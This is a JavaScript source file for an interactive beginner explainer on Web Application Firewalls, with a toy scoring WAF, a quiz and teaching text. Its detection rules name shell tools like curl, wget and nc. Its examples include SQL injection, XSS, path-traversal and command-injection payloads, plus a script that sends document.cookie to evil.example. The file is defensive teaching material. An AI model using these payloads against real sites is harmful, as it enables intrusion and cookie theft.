/* =====================================================================
   explainers/waf.js: "WAF: the bouncer for your website"
   ===================================================================== */

/* ------------------------------------------------------------------ */
/*  WAF: the bouncer for your website                                 */
/* ------------------------------------------------------------------ */
(function () {
  /* A toy rule set in the spirit of real WAF rules (e.g. OWASP CRS).
     Each match adds points; at or over the threshold, the request is blocked. */
  const RULES = [
    { id: 1001, cat: 'SQLi', name: 'Quote followed by OR/AND comparison', score: 5, re: /['"`]\s*\)?\s*(or|and)\s+[\w'"]+\s*(=|<|>|like\b)/i },
    { id: 1002, cat: 'SQLi', name: 'UNION SELECT',                        score: 5, re: /union\s+(all\s+)?select/i },
    { id: 1003, cat: 'SQLi', name: 'Stacked query (; DROP …)',            score: 5, re: /;\s*(drop|delete|insert|update|shutdown)\b/i },
    { id: 1004, cat: 'SQLi', name: 'SQL comment sequence',                score: 2, re: /--(\s|$)|\/\*/ },
    { id: 1005, cat: 'SQLi', name: 'Single quote in input',               score: 3, re: /'/ },
    { id: 2001, cat: 'XSS',  name: '<script> tag',                        score: 5, re: /<\s*script\b/i },
    { id: 2002, cat: 'XSS',  name: 'HTML event handler (onerror= …)',     score: 5, re: /<[^>]*\bon[a-z]+\s*=/i },
    { id: 2003, cat: 'XSS',  name: 'javascript: URL',                     score: 5, re: /javascript\s*:/i },
    { id: 3001, cat: 'LFI',  name: 'Path traversal (../)',                score: 5, re: /\.\.[\/\\]/ },
    { id: 3002, cat: 'LFI',  name: 'Sensitive OS file',                   score: 5, re: /\/etc\/(passwd|shadow|hosts)\b|\b(boot|win)\.ini\b/i },
    { id: 4001, cat: 'RCE',  name: 'Shell command chaining',              score: 5, re: /(;|\|\|?|&&|`|\$\()\s*(cat|ls|id|whoami|uname|curl|wget|nc|bash|sh|ping)\b/i },
  ];
  const LEVELS = { relaxed: 10, balanced: 5, paranoid: 3 };
  const PRESETS = [
    ['gaming laptop', 'normal search'],
    ["Siobhan O'Brien", 'a real name'],
    ["' OR 1=1 --", 'SQL injection'],
    ['1 UNION/**/SELECT password FROM users', 'SQLi with a comment trick'],
    ['<script>alert(1)</script>', 'XSS'],
    ['<img src=x onerror=alert(1)>', 'sneakier XSS'],
    ['%253Cscript%253E', 'double-encoded'],
    ['../../../etc/passwd', 'path traversal'],
    ['x; cat /etc/passwd', 'command injection'],
  ];

  function inspect(raw) {
    // Normalise first: attackers hide payloads behind URL encoding and comments.
    let decoded = raw, layers = 0;
    for (let i = 0; i < 4; i++) {
      let next;
      try { next = decodeURIComponent(decoded.replace(/\+/g, ' ')); } catch (_) { break; }
      if (next === decoded) break;
      decoded = next; layers++;
    }
    const norm = decoded.replace(/\/\*.*?\*\//g, ' ').replace(/\s+/g, ' ');
    const text = decoded + '\n' + norm;
    const hits = RULES.filter(r => r.re.test(text));
    if (layers > 1) hits.push({ id: 9001, cat: 'Evasion', name: 'Encoded more than once (double URL-encoding)', score: 3 });
    return { decoded: norm, layers, hits, score: hits.reduce((s, r) => s + r.score, 0) };
  }

  /* "Be the bouncer" rounds */
  const ROUNDS = [
    { q: 'GET /shop?search=gaming+laptop', answer: 0,
      why: 'Totally normal. Someone wants a laptop. Let them shop!' },
    { q: "GET /item?id=1' UNION SELECT username,password FROM users--", answer: 1,
      why: 'SQL injection. The quote closes the app\'s query and UNION SELECT bolts on a second one that dumps the users table.' },
    { q: 'POST /comments\n\nGreat post! <script>fetch("//evil.example?c="+document.cookie)</script>', answer: 1,
      why: 'Stored XSS. If saved, every visitor\'s browser would run that script and mail their cookies to the attacker.' },
    { q: "GET /profile?name=Siobhan+O'Brien", answer: 0,
      why: 'Trap! It has a quote, but it\'s just an Irish surname. Blocking this is a false positive: a real customer who now cannot sign up.' },
    { q: 'GET /download?file=../../../../etc/passwd', answer: 1,
      why: 'Path traversal. Each ../ climbs a folder out of the downloads directory, heading for system files.' },
    { q: '487 × POST /login from 203.0.113.7 in 10 seconds\nusername=admin&password=…', answer: 1,
      why: 'Each request looks fine alone, but 487 logins in 10 s is password guessing / credential stuffing. Rate limiting catches it.' },
    { q: 'GET /api/orders/1338\n(signed in as the customer who owns order 1337)', answer: 0,
      why: 'A WAF would let this through, because it looks perfectly normal. Whether you may see order 1338 is an access-control question only the app can answer (an IDOR bug). Fix it in code.' },
    { q: 'GET /search?q=%253Cscript%253Ealert(1)%253C/script%253E', answer: 1,
      why: 'Double-encoded XSS. %25 decodes to %, so this becomes %3Cscript%3E, then &lt;script&gt;. Good WAFs decode until it stops changing.' },
  ];

  const esc = EX.esc;

  const html = `
<header class="ex-hero">
  <div class="ex-kicker">cyber-explained / 01</div>
  <h1>WAF: the bouncer for your website</h1>
  <p class="ex-lead">A <b>Web Application Firewall</b> stands in front of a website and inspects every request before it gets in.
  Suspicious ones get turned away at the door, and the website never even sees them.</p>
  <div class="ex-pills"><span>Beginner</span><span>~5 min</span><span>Interactive</span></div>
</header>

<div class="ex-tldr"><b>TL;DR</b> A WAF reads web traffic (URLs, headers, cookies, form data) and blocks requests that look like attacks,
such as SQL injection or XSS. It's a great extra layer, but it guesses from what requests <i>look like</i>, so it can be fooled,
and it can't fix bugs in your actual code.</div>

<h2>Meet the cast</h2>
<div class="ex-cast">
  <div><span class="ex-emo">🏢</span><b>The club</b><p>Your web app: the shop, the login page, the API.</p></div>
  <div><span class="ex-emo">🚶</span><b>The guests</b><p>HTTP requests. Millions of them, mostly harmless, a few up to no good.</p></div>
  <div><span class="ex-emo">🕴️</span><b>The bouncer</b><p>The WAF. Checks every guest against the rules before the door opens.</p></div>
</div>

<h2>Watch the door</h2>
<div class="ex-flow">
  <div class="ex-node"><span class="ex-emo">🌐</span>Internet</div>
  <div class="ex-lane"><div class="ex-shield" title="WAF">🛡️<small>WAF</small></div></div>
  <div class="ex-node"><span class="ex-emo">🖥️</span>Your app</div>
</div>
<div class="ex-count"><span class="ok">● <b data-c="ok">0</b> let in</span><span class="bad">● <b data-c="bad">0</b> bounced</span></div>

<h2>Isn't that just a firewall?</h2>
<div class="ex-vs">
  <div><h3>🧱 Network firewall</h3><p class="ex-sub">Checks your <b>ID</b> at the gate</p>
    <ul><li>Looks at <i>where</i> traffic is from and going: IP addresses and ports</li><li>"Port 443 from anywhere: OK. Port 22 from strangers: no."</li><li>Has no idea what's <i>inside</i> a web request</li></ul></div>
  <div><h3>🛡️ WAF</h3><p class="ex-sub">Checks what's <b>in your bag</b></p>
    <ul><li>Reads the request itself: URL, headers, cookies, body</li><li>"This search box contains SQL. Nope."</li><li>Works at layer 7 (the application layer), so it speaks HTTP</li></ul></div>
</div>
<p>You usually want both. The firewall keeps out people who shouldn't be at the door at all. The WAF checks the people who are. (${EX.link('firewall', 'Network firewalls explained →')})</p>

<h2>How the bouncer decides</h2>
<div class="ex-cards">
  <div><b>📋 Blocklist (signatures)</b><p>A list of known-bad patterns, like <code>&lt;script&gt;</code> or <code>UNION SELECT</code>. Easy to set up, but only catches tricks it already knows.</p></div>
  <div><b>✅ Allowlist (positive model)</b><p>"The <code>age</code> field is 1–3 digits. Anything else gets rejected." Very strict, very safe, but more work to set up.</p></div>
  <div><b>🧮 Anomaly scoring</b><p>Every suspicious thing adds points. Cross the threshold and you're out. One odd quote is fine; a quote <i>plus</i> SQL keywords is not.</p></div>
  <div><b>⏱️ Rate limits &amp; bot checks</b><p>Each request can look innocent, but 500 logins a minute from one IP is not a person, it's a script.</p></div>
</div>

<h2>Try to sneak past</h2>
<p>This is a tiny WAF that runs right in your browser. Type something into the "search box" (or pick an example) and see what the bouncer thinks.
Then change the strictness and see how <i>O'Brien</i> gets caught out.</p>
<div class="ex-lab">
  <div class="ex-lab-in">
    <label class="ex-url"><span>GET /search?q=</span><input class="field" spellcheck="false" autocomplete="off" value="gaming laptop" aria-label="Search box input"></label>
    <div class="ex-presets">${PRESETS.map(([v, l]) => `<button type="button" data-v="${esc(v)}" title="${esc(v)}">${esc(l)}</button>`).join('')}</div>
    <div class="ex-level" role="radiogroup" aria-label="Strictness">Strictness:
      ${Object.keys(LEVELS).map(k => `<label><input type="radio" name="ex-lvl" value="${k}" ${k === 'balanced' ? 'checked' : ''}> ${k} <small>(block at ${LEVELS[k]})</small></label>`).join('')}
    </div>
  </div>
  <div class="ex-lab-out" aria-live="polite"></div>
</div>

<h2>Be the bouncer</h2>
<p>Your turn. For each request, would you let it in or turn it away? Some of these are tricky.</p>
<div class="ex-game" aria-live="polite"></div>

<h2>Where does a WAF live?</h2>
<div class="ex-cards three">
  <div><b>☁️ At the edge</b><p>A cloud or CDN service (e.g. Cloudflare, AWS WAF, Akamai) filters traffic before it even reaches your server.</p></div>
  <div><b>🔁 Reverse proxy</b><p>Software in front of your app, like ModSecurity with the open-source OWASP Core Rule Set.</p></div>
  <div><b>🧩 In the app</b><p>A plugin or middleware inside the app itself. It sees the most context, but it has to run on every server.</p></div>
</div>

<h2>What a WAF can't save you from</h2>
<ul class="ex-cant">
  <li><b>Broken access control.</b> "Show me order 1338" looks perfectly normal. Only your code knows it isn't yours.</li>
  <li><b>Logic bugs.</b> Applying a discount code 40 times isn't an "attack pattern", it's a missing check.</li>
  <li><b>Valid logins.</b> A stolen password typed correctly looks like a happy customer. (That's what ${EX.link('mfa', 'MFA')} is for.)</li>
  <li><b>Clever bypasses.</b> Pattern-matching is guesswork. Attackers keep finding new encodings and tricks the rules don't know yet.</li>
</ul>
<blockquote>A WAF is a seatbelt, not a force field. Wear it, and still drive carefully: validate input, use parameterised queries, encode output, and patch things.</blockquote>
<p>One thing it's <i>great</i> at is buying time. When a new bug drops, a WAF rule (a "virtual patch") can block it in minutes while the real fix gets written, tested and shipped.</p>

<h2>Cheat sheet</h2>
<dl class="ex-gloss">
  <dt>WAF</dt><dd>Web Application Firewall. It filters HTTP(S) traffic to and from a web app.</dd>
  <dt>False positive</dt><dd>A good request gets blocked (poor O'Brien).</dd>
  <dt>False negative</dt><dd>A bad request slips through.</dd>
  <dt>Detection mode</dt><dd>It logs instead of blocking. Run in this mode first to tune the rules without breaking the site.</dd>
  <dt>Virtual patch</dt><dd>A WAF rule that blocks a known bug until the code is fixed.</dd>
  <dt>OWASP CRS</dt><dd>A free, widely used set of WAF rules for common attacks.</dd>
</dl>`;

  function init(root) {
    const timers = new Set(), anims = new Set();
    const later = (fn, ms) => { const t = setTimeout(() => { timers.delete(t); fn(); }, ms); timers.add(t); };

    /* ---- 1. the animated door ---- */
    const lane = root.querySelector('.ex-lane'), shield = root.querySelector('.ex-shield');
    const counts = { ok: 0, bad: 0 };
    const FLOW = [
      ['GET /', 1], ['GET /shop?q=shoes', 1], ["?id=1' OR 1=1--", 0], ['POST /cart', 1], ['GET /img/logo.png', 1],
      ['<script>alert(1)</script>', 0], ['GET /about', 1], ['../../etc/passwd', 0], ['POST /login', 1],
      ['GET /blog/waf-101', 1], ['UNION SELECT *', 0], ['GET /api/products', 1], ['; cat /etc/shadow', 0],
    ];
    const still = matchMedia('(prefers-reduced-motion: reduce)').matches;
    let fi = 0;
    function spawn() {
      if (!root.isConnected) return;
      if (!document.hidden && lane.clientWidth > 100) {
        const [label, ok] = FLOW[fi++ % FLOW.length];
        const chip = document.createElement('div');
        chip.className = 'ex-chip ' + (ok ? 'ok' : 'bad');
        chip.textContent = label;
        lane.appendChild(chip);
        const L = lane.clientWidth, w = chip.offsetWidth, mid = L / 2 - shield.offsetWidth / 2 - 4, speed = 150;
        let a;
        if (ok) {
          a = chip.animate([{ transform: `translateX(${-w}px)` }, { transform: `translateX(${L}px)` }], { duration: (L + w) / speed * 1000, easing: 'linear' });
          a.onfinish = () => { counts.ok++; tally(); };
        } else {
          const t1 = (mid + w) / speed * 1000, total = t1 + 900;
          a = chip.animate([
            { transform: `translateX(${-w}px)`, opacity: 1 },
            { transform: `translateX(${mid - w}px)`, opacity: 1, offset: t1 / total },
            { transform: `translateX(${mid - w - 30}px) translateY(6px) rotate(-8deg)`, opacity: 1, offset: (t1 + 250) / total },
            { transform: `translateX(${mid - w - 60}px) translateY(70px) rotate(-25deg)`, opacity: 0 },
          ], { duration: total, easing: 'linear' });
          later(() => { shield.classList.add('hit'); later(() => shield.classList.remove('hit'), 350); }, t1);
          a.onfinish = () => { counts.bad++; tally(); };
        }
        anims.add(a);
        a.addEventListener('finish', () => { anims.delete(a); chip.remove(); });
      }
      later(spawn, 1500);
    }
    function tally() { root.querySelector('[data-c="ok"]').textContent = counts.ok; root.querySelector('[data-c="bad"]').textContent = counts.bad; }
    if (still) {
      lane.insertAdjacentHTML('beforeend', '<div class="ex-chip ok" style="left:8px">GET /shop</div><div class="ex-chip bad" style="right:8px">\' OR 1=1--</div>');
    } else spawn();

    /* ---- 2. the playground ---- */
    const input = root.querySelector('.ex-lab input'), out = root.querySelector('.ex-lab-out');
    const level = () => root.querySelector('input[name="ex-lvl"]:checked').value;
    function check() {
      const v = input.value, max = LEVELS[level()], r = inspect(v), blocked = r.score >= max;
      const pct = Math.min(100, r.score / 10 * 100);
      out.innerHTML = !v.trim() ? '<p class="ex-muted">Type something above…</p>' : `
        <div class="ex-verdict ${blocked ? 'bad' : 'ok'}">${blocked ? '🚫 403 Forbidden: bounced at the door' : '✅ 200 OK: forwarded to the app'}</div>
        <div class="ex-meter" title="Anomaly score ${r.score} / threshold ${max}"><i style="width:${pct}%"></i><b style="left:${Math.min(100, max * 10)}%"></b></div>
        <div class="ex-meta">Anomaly score <b>${r.score}</b> · block at <b>${max}</b>${r.layers ? ` · URL-decoded ${r.layers}×` : ''}</div>
        ${r.layers || r.decoded !== v ? `<div class="ex-norm"><span>What the WAF actually checks after decoding:</span><code>${esc(r.decoded)}</code></div>` : ''}
        ${r.hits.length ? `<ul class="ex-hits">${r.hits.map(h => `<li><span class="ex-cat">${h.cat}</span>${esc(h.name)}<b>+${h.score}</b></li>`).join('')}</ul>`
          : '<p class="ex-muted">No rules matched. Nothing suspicious here.</p>'}
        ${blocked && r.hits.length === 1 && r.hits[0].id === 1005 ? '<p class="ex-note">😬 That\'s a <b>false positive</b>. Paranoid settings catch more attacks, and more innocent people too.</p>' : ''}`;
    }
    input.addEventListener('input', check);
    root.querySelectorAll('input[name="ex-lvl"]').forEach(x => x.addEventListener('change', check));
    root.querySelector('.ex-presets').addEventListener('click', e => {
      const b = e.target.closest('button'); if (!b) return;
      input.value = b.dataset.v; check();
    });
    check();

    /* ---- 3. the game ---- */
    EX.quiz(root.querySelector('.ex-game'), ROUNDS, {
      label: 'Request', choices: ['✅ Let it in', '🚫 Bounce it'],
      rank: (s, n) => s === n ? '🏆 Head of Security' : s >= 6 ? '🕴️ Certified Bouncer' : s >= 4 ? '🙂 Trainee Bouncer' : '🚪 Accidentally Holding The Door Open',
      outro: 'Notice how round 7 was "let it in"? A WAF only judges what requests look like. Some bugs only your code can catch.',
    });

    return () => { timers.forEach(clearTimeout); anims.forEach(a => a.cancel()); };
  }

  EXPLAINERS.waf = { html, init };
})();
